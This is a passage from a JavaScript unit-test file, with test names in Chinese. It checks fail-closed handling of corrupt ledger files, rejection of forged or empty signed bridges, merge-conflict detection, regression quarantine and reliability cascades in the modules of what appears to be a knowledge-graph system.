  } finally { fsX.rmSync(d, { recursive: true, force: true }); }
});

test('批ABC-3 closure_ledger：缺文件=正常空账本；损坏文件=corrupt 且闸门 fail-closed', () => {
  const d = tmpDir('abc3');
  try {
    const f = pathX.join(d, 'l.json');
    const missing = _clLoad(f);
    assert.equal(missing.corrupt, undefined);
    assert.equal(_clGate(missing).canSwitchTopic, true);
    fsX.writeFileSync(f, '{not json');
    const bad = _clLoad(f);
    assert.equal(bad.corrupt, true);
    const g = _clGate(bad);
    assert.equal(g.canSwitchTopic, false); assert.equal(g.corrupt, true); assert.equal(g.reason, 'LEDGER_CORRUPT');
    fsX.writeFileSync(f, JSON.stringify({ loops: 1, closed: [] }));
    assert.equal(_clLoad(f).corrupt, true);
    const l = _clNew(); _clAdd(l, { id: 'a', title: 't', verbatimRef: 'r' }); _clSave(f, l);
    assert.equal(_clLoad(f).corrupt, undefined);
  } finally { fsX.rmSync(d, { recursive: true, force: true }); }
});

test('批ABC-4 sheaf_glue：UNCERTAIN 下 key 不在两侧 scope/values 的空桥不得 BRIDGED', () => {
  const d = tmpDir('abc4');
  try {
    const A = _sgSec({ scope: ['x'], values: { x: 1 }, objectId: 'o1' });
    const B = _sgSec({ scope: ['y'], values: { y: 2 }, objectId: 'o2' });
    const empty = _sgSign(d, { from: 'A', to: 'B', key: 'zzz', leftValue: 1, rightValue: 2 });
    const r = _sgApply([A, B], [empty], { dataDir: d });
    assert.equal(r.verdict, 'UNCERTAIN'); assert.equal(r.bridged, false);
    const real = _sgSign(d, { from: 'A', to: 'B', key: 'x', leftValue: 1, rightValue: 2 });
    assert.equal(_sgApply([A, B], [empty, real], { dataDir: d }).verdict, 'BRIDGED');
  } finally { fsX.rmSync(d, { recursive: true, force: true }); }
});

test('批ABC-5 cognitive_manifold：显式传全非法 requiredFibers 报错；未传/空数组仍用默认', () => {
  const m = _cmNew('t'); _cmRec(m, 'logic', { status: 'pass', evidenceRef: 'e' });
  const bad = _cmEval(m, { requiredFibers: ['lgoic'] });
  assert.equal(bad.ok, false); assert.equal(bad.error, 'INVALID_REQUIRED_FIBERS'); assert.deepEqual(bad.invalidFibers, ['lgoic']);
  assert.equal(_cmEval(m, { requiredFibers: [] }).requiredFibers.length, 5);
  assert.equal(_cmEval(m).requiredFibers.length, 5);
});

test('批ABC-6 multi_subject_del：undefined 与 {} / null / 类型不同 绝不 AGREED', () => {
  const st = (v2) => _mvMerge([{ slot: 's', value: undefined, verbatimRef: 'r', agentId: 'a' }, { slot: 's', value: v2, verbatimRef: 'r', agentId: 'b' }]).merged[0].status;
  assert.equal(st({}), 'CONFLICT');
  assert.equal(st(null), 'CONFLICT');
  assert.equal(st(undefined), 'AGREED');
  assert.equal(_mvMerge([{ slot: 's', value: 1, verbatimRef: 'r' }, { slot: 's', value: '1', verbatimRef: 'r' }]).merged[0].status, 'CONFLICT');
});

test('批ABC-7 niche_restructurer：退化时 archived 里被触及的条目也被隔离', () => {
  const bank = { items: {}, archived: { z: { grade: 'A' } } };
  const r = _nrGate(bank, { baselineScore: 1, currentScore: 0.5, touchedIds: ['z'] });
  assert.deepEqual(r.quarantinedIds, ['z']);
  assert.equal(bank.archived.z.grade, 'QUARANTINED_REGRESSION');
});

test('批ABC-8 living_world_atlas：上游节点 post 的概念被证伪时，下游 pre 引用该概念名也级联降权', () => {
  const at = _awNew();
  _awUp(at, 'd', { id: 'up', pre: [], post: ['conceptX'], sourceTier: 'physical_test', ref: 'r1', supports: false });
  _awUp(at, 'd', { id: 'down', pre: ['conceptX'], post: ['out'], sourceTier: 'physical_test', ref: 'r2' });
  const before = at.worlds.d.nodes.down.reliability;
  _awTick(at);
  assert.equal(at.worlds.d.nodes.down.upstreamRefuted, true);
  assert.ok(at.worlds.d.nodes.down.reliability < before);
});

import { checkGlueWithBridges as _sgCheckB, checkGlue as _sgCheck } from '../core/sheaf_glue.mjs';
import { closureLedgerStatus as _clStatus } from '../core/closure_ledger.mjs';

test('批D-D1 closure_ledger：损坏账本物理拒绝被覆写，closureLedgerStatus 暴露 corrupt', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'cl-corrupt-'));
  const file = path.join(dir, 'closure_ledger.json');
  fs.writeFileSync(file, '{broken json', 'utf8');
  const l = _clLoad(file);
  assert.equal(l.corrupt, true);
  const r = _clSave(file, l);
  assert.deepEqual(r, { ok: false, error: 'REFUSE_OVERWRITE_CORRUPT' });
  assert.equal(fs.readFileSync(file, 'utf8'), '{broken json');
  assert.equal(_clStatus(dir).corrupt, true);
  assert.equal(_clStatus(fs.mkdtempSync(path.join(os.tmpdir(), 'cl-ok-'))).corrupt, false);
});

test('批D-D3 sheaf_glue：checkGlueWithBridges 传 verify:false 也不能绕过签章校验（伪桥必挂，空桥必挂）', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sg-verify-'));
  const c1 = _sgSec({ source: 'A', scope: ['port'], values: { port: 1 } });
  const c2 = _sgSec({ source: 'B', scope: ['port'], values: { port: 2 } });
  assert.equal(_sgCheck([c1, c2]).verdict, 'CONFLICT');
  const forged = { from: c1.id, to: c2.id, key: 'port', leftValue: 1, rightValue: 2, relation: 'equivalence', sig: 'forged' };
  const r = _sgCheckB([c1, c2], [forged], { dataDir: dir, verify: false });
  assert.notEqual(r.verdict, 'BRIDGED');
  assert.equal(_sgCheckB([c1, c2], [], { dataDir: dir, verify: false }).verdict, 'CONFLICT');
  const real = _sgSign(dir, { from: c1.id, to: c2.id, key: 'port', leftValue: 1, rightValue: 2 });
  assert.equal(_sgCheckB([c1, c2], [real], { dataDir: dir, verify: false }).verdict, 'BRIDGED');
});

test('批D-D5 living_world_atlas：旧涌现节点 d=0.9 时，重算后的新涌现节点 u 仍 >= U_FLOOR(0.45)', () => {
  const at = _awNew();
  _awUp(at, 'a', { id: 'na', pre: ['shared'], post: ['x'], sourceTier: 'physical_test', ref: 'r1' });
  _awUp(at, 'b', { id: 'nb', pre: ['shared'], post: ['y'], sourceTier: 'physical_test', ref: 'r2' });
  _awTick(at);
  const dom = Object.keys(at.worlds).find((k) => at.worlds[k].nodes['na~nb']);
  assert.ok(dom, '应已涌现 na~nb');
  at.worlds[dom].nodes['na~nb'].epistemic.d = 0.9;
  _awTick(at);
  const e = at.worlds[dom].nodes['na~nb'].epistemic;
  assert.ok(e.u >= 0.45 - 1e-9, `u=${e.u}`);
});
